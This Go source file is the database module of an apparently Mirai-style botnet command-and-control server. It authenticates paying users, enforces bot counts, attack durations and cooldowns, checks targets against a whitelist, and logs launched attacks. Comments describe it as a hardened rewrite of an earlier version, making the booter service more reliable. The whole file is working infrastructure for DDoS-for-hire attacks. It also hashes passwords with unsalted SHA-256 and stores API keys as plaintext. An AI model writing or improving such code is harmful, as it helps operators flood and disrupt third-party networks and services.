package main

import (
	"context"
	"crypto/sha256"
	"crypto/subtle"
	"database/sql"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"log"
	"net"
	"os"
	"strings"
	"time"

	"github.com/go-sql-driver/mysql"
)

// Passwords are stored as "sha256:<hex>". Legacy plaintext rows are still
// accepted at login and are upgraded to the hashed form transparently after
// the first successful login. API keys remain plaintext because clients send
// them on every request and the original tooling reads the api_key column.
const passwordHashPrefix = "sha256:"

// Explicit SQL constants. All user supplied values are passed as placeholders.
const (
	sqlSelectLoginUser     = "SELECT username, max_bots, admin, password FROM users WHERE username = ? AND (wrc = 0 OR (UNIX_TIMESTAMP() - last_paid < `intvl` * 24 * 60 * 60)) LIMIT 1"
	sqlUpdatePasswordCAS   = "UPDATE users SET password = ? WHERE username = ? AND password = ?"
	sqlInsertUser          = "INSERT INTO users (username, password, max_bots, admin, last_paid, cooldown, duration_limit) VALUES (?, ?, ?, 0, UNIX_TIMESTAMP(), ?, ?)"
	sqlSelectWhitelist     = "SELECT prefix, netmask FROM whitelist"
	sqlSelectUserLimits    = "SELECT id, duration_limit, cooldown FROM users WHERE username = ? FOR UPDATE"
	sqlSelectRecentHistory = "SELECT time_sent, duration FROM history WHERE user_id = ? AND (time_sent + duration + ?) > UNIX_TIMESTAMP() ORDER BY time_sent DESC LIMIT 1 FOR UPDATE"
	sqlInsertHistory       = "INSERT INTO history (user_id, time_sent, duration, command, max_bots) VALUES (?, UNIX_TIMESTAMP(), ?, ?, ?)"
	sqlSelectAPIKey        = "SELECT username, max_bots, admin FROM users WHERE api_key = ? AND api_key <> '' LIMIT 1"
)

var errAccountTerminated = errors.New("Your access has been terminated")

type Database struct {
	db *sql.DB
}

type AccountInfo struct {
	username string
	maxBots  int
	admin    int
}

// OpenDatabase creates a bounded connection pool and verifies connectivity.
func OpenDatabase(ctx context.Context, cfg *Config) (*Database, error) {
	db, err := sql.Open("mysql", cfg.dbDSN)
	if err != nil {
		return nil, fmt.Errorf("open MySQL connection pool: %w", err)
	}
	db.SetMaxOpenConns(cfg.DBMaxOpenConns)
	db.SetMaxIdleConns(cfg.DBMaxIdleConns)
	db.SetConnMaxLifetime(cfg.DBConnMaxLifetime)
	pingCtx, cancel := context.WithTimeout(ctx, cfg.DBTimeout)
	defer cancel()
	if err := db.PingContext(pingCtx); err != nil {
		_ = db.Close()
		return nil, fmt.Errorf("ping MySQL database: %w", err)
	}
	return &Database{db: db}, nil
}

// newDatabase wraps an existing *sql.DB. Used by tests with sqlmock.
func newDatabase(db *sql.DB) *Database {
	return &Database{db: db}
}

func (d *Database) Close() error {
	if d == nil || d.db == nil {
		return nil
	}
	return d.db.Close()
}

func (d *Database) Ping(ctx context.Context) error {
	return d.db.PingContext(ctx)
}

// InitSchema executes a schema file on a dedicated connection with
// multiStatements enabled. Normal CNC connections keep multiStatements off.
func InitSchema(ctx context.Context, cfg *Config, path string) error {
	parsed, err := mysql.ParseDSN(cfg.dbDSN)
	if err != nil {
		return fmt.Errorf("invalid MySQL DSN: %v", err)
	}
	parsed.MultiStatements = true
	db, err := sql.Open("mysql", parsed.FormatDSN())
	if err != nil {
		return fmt.Errorf("open schema connection: %w", err)
	}
	data, err := os.ReadFile(path)
	if err != nil {
		_ = db.Close()
		return fmt.Errorf("read schema file %s: %w", path, err)
	}
	const maxSchemaBytes = 1 << 20
	if len(data) > maxSchemaBytes {
		_ = db.Close()
		return fmt.Errorf("schema file %s exceeds %d bytes", path, maxSchemaBytes)
	}
	execCtx, cancel := context.WithTimeout(ctx, 30*time.Second)
	defer cancel()
	if _, err := db.ExecContext(execCtx, string(data)); err != nil {
		_ = db.Close()
		return fmt.Errorf("apply schema %s: %w", path, err)
	}
	if err := db.Close(); err != nil {
		return fmt.Errorf("close schema connection: %w", err)
	}
	return nil
}

func hashPassword(password string) string {
	sum := sha256.Sum256([]byte(password))
	return passwordHashPrefix + hex.EncodeToString(sum[:])
}

// verifyPassword checks a supplied password against a stored value. The
// second result reports whether the stored value is legacy plaintext and
// should be upgraded to a hash after a successful login.
func verifyPassword(stored, supplied string) (ok bool, needsUpgrade bool) {
	if strings.HasPrefix(stored, passwordHashPrefix) {
		want := strings.TrimPrefix(stored, passwordHashPrefix)
		got := hashPassword(supplied)[len(passwordHashPrefix):]
		return subtle.ConstantTimeCompare([]byte(want), []byte(got)) == 1, false
	}
	if stored == "" || supplied == "" {
		return false, false
	}
	return subtle.ConstantTimeCompare([]byte(stored), []byte(supplied)) == 1, true
}

// TryLogin verifies credentials. It returns a non-nil error only for database
// failures; unknown users and bad passwords return (false, zero, nil).
func (d *Database) TryLogin(ctx context.Context, username, password string) (bool, AccountInfo, error) {
	var info AccountInfo
	var stored sql.NullString
	err := d.db.QueryRowContext(ctx, sqlSelectLoginUser, username).Scan(&info.username, &info.maxBots, &info.admin, &stored)
	if err != nil {
		if errors.Is(err, sql.ErrNoRows) {
			// Burn comparable time so unknown usernames are not trivially
			// distinguishable from wrong passwords by timing.
			_, _ = verifyPassword(passwordHashPrefix+strings.Repeat("0", 64), password)
			return false, AccountInfo{}, nil
		}
		return false, AccountInfo{}, fmt.Errorf("login query: %w", err)
	}
	if !stored.Valid || stored.String == "" {
		return false, AccountInfo{}, nil
	}
	ok, needsUpgrade := verifyPassword(stored.String, password)
	if !ok {
		return false, AccountInfo{}, nil
	}
	if needsUpgrade {
		// Compare-and-swap on the old value so a concurrent password change
		// is never overwritten.
		if _, err := d.db.ExecContext(ctx, sqlUpdatePasswordCAS, hashPassword(password), username, stored.String); err != nil {
			log.Printf("password hash upgrade failed for user %q: %v", username, err)
		}
	}
	return true, info, nil
}

// CreateUser inserts a new non-admin account. It returns (false, nil) when
// the username already exists (MySQL duplicate key 1062).
func (d *Database) CreateUser(ctx context.Context, username, password string, maxBots, durationLimit, cooldown int) (bool, error) {
	res, err := d.db.ExecContext(ctx, sqlInsertUser, username, hashPassword(password), maxBots, cooldown, durationLimit)
	if err != nil {
		var mysqlErr *mysql.MySQLError
		if errors.As(err, &mysqlErr) && mysqlErr.Number == 1062 {
			return false, nil
		}
		return false, fmt.Errorf("create user: %w", err)
	}
	affected, err := res.RowsAffected()
	if err != nil {
		return false, fmt.Errorf("create user rows affected: %w", err)
	}
	if affected != 1 {
		return false, fmt.Errorf("create user: unexpected affected rows %d", affected)
	}
	return true, nil
}

// parseWhitelistEntry converts a whitelist row into a 32-bit IPv4 address and
// prefix length. Invalid rows (bad IP, IPv6, mask > 32) return ok=false and
// are skipped by the caller; the database value can never panic the CNC.
func parseWhitelistEntry(prefix string, netmask uint8) (addr uint32, bits uint8, ok bool) {
	ip := net.ParseIP(strings.TrimSpace(prefix))
	if ip == nil {
		return 0, 0, false
	}
	v4 := ip.To4()
	if v4 == nil {
		return 0, 0, false
	}
	if netmask > 32 {
		return 0, 0, false
	}
	return binary.BigEndian.Uint32(v4), netmask, true
}

// prefixesOverlap reports whether two IPv4 prefixes share at least one
// address. It is correct for every prefix length from /0 to /32: /0 overlaps
// everything, /32 compares complete addresses.
func prefixesOverlap(aAddr uint32, aBits uint8, bAddr uint32, bBits uint8) bool {
	if aBits > 32 || bBits > 32 {
		return false
	}
	bits := aBits
	if bBits < bits {
		bits = bBits
	}
	if bits == 0 {
		return true
	}
	shift := 32 - bits
	return (aAddr >> shift) == (bAddr >> shift)
}

// ContainsWhitelistedTargets returns true when any attack target overlaps a
// whitelist entry. A database error is returned to the caller, which must
// treat it as a denial (the original code returned false and let the attack
// through on error).
func (d *Database) ContainsWhitelistedTargets(ctx context.Context, attack *Attack) (bool, error) {
	if attack == nil {
		return false, errors.New("nil attack")
	}
	rows, err := d.db.QueryContext(ctx, sqlSelectWhitelist)
	if err != nil {
		return false, fmt.Errorf("whitelist query: %w", err)
	}
	defer rows.Close()

	for rows.Next() {
		var prefix string
		var netmask uint8
		if err := rows.Scan(&prefix, &netmask); err != nil {
			return false, fmt.Errorf("whitelist scan: %w", err)
		}
		wlAddr, wlBits, ok := parseWhitelistEntry(prefix, netmask)
		if !ok {
			log.Printf("ignoring invalid whitelist entry prefix=%q netmask=%d", prefix, netmask)
			continue
		}
		for attackAddr, attackBits := range attack.Targets {
			if prefixesOverlap(wlAddr, wlBits, attackAddr, attackBits) {
				if err := rows.Close(); err != nil {
					return false, fmt.Errorf("whitelist rows close: %w", err)
				}
				return true, nil
			}
		}
	}
	if err := rows.Err(); err != nil {
		return false, fmt.Errorf("whitelist rows: %w", err)
	}
	if err := rows.Close(); err != nil {
		return false, fmt.Errorf("whitelist rows close: %w", err)
	}
	return false, nil
}

// CanLaunchAttack atomically checks a user's duration limit and cooldown and
// records the attack in history. The user row is locked FOR UPDATE so two
// concurrent requests from the same account cannot both pass the cooldown
// check and insert duplicate history rows.
func (d *Database) CanLaunchAttack(ctx context.Context, username string, duration uint32, fullCommand string, maxBots int, allowConcurrent int) (bool, error) {
	tx, err := d.db.BeginTx(ctx, nil)
	if err != nil {
		return false, fmt.Errorf("begin attack transaction: %w", err)
	}
	finished := false
	defer func() {
		if !finished {
			_ = tx.Rollback()
		}
	}()

	var userId, durationLimit, cooldown int64
	if err := tx.QueryRowContext(ctx, sqlSelectUserLimits, username).Scan(&userId, &durationLimit, &cooldown); err != nil {
		if errors.Is(err, sql.ErrNoRows) {
			return false, errAccountTerminated
		}
		return false, fmt.Errorf("user limits query: %w", err)
	}
	if durationLimit > 0 && int64(duration) > durationLimit {
		return false, fmt.Errorf("You may not send attacks longer than %d seconds.", durationLimit)
	}
	if allowConcurrent == 0 {
		var timeSent, historyDuration int64
		err := tx.QueryRowContext(ctx, sqlSelectRecentHistory, userId, cooldown).Scan(&timeSent, &historyDuration)
		if err == nil {
			wait := timeSent + historyDuration + cooldown - time.Now().Unix()
			if wait < 0 {
				wait = 0
			}
			return false, fmt.Errorf("Please wait %d seconds before sending another attack", wait)
		}
		if !errors.Is(err, sql.ErrNoRows) {
			return false, fmt.Errorf("attack history query: %w", err)
		}
	}
	if _, err := tx.ExecContext(ctx, sqlInsertHistory, userId, duration, fullCommand, maxBots); err != nil {
		return false, fmt.Errorf("history insert: %w", err)
	}
	if err := tx.Commit(); err != nil {
		return false, fmt.Errorf("commit attack transaction: %w", err)
	}
	finished = true
	return true, nil
}

// CheckApiCode resolves an API key to its account.
func (d *Database) CheckApiCode(ctx context.Context, apikey string) (bool, AccountInfo, error) {
	if apikey == "" {
		return false, AccountInfo{}, nil
	}
	var info AccountInfo
	err := d.db.QueryRowContext(ctx, sqlSelectAPIKey, apikey).Scan(&info.username, &info.maxBots, &info.admin)
	if err != nil {
		if errors.Is(err, sql.ErrNoRows) {
			return false, AccountInfo{}, nil
		}
		return false, AccountInfo{}, fmt.Errorf("api key query: %w", err)
	}
	return true, info, nil
}
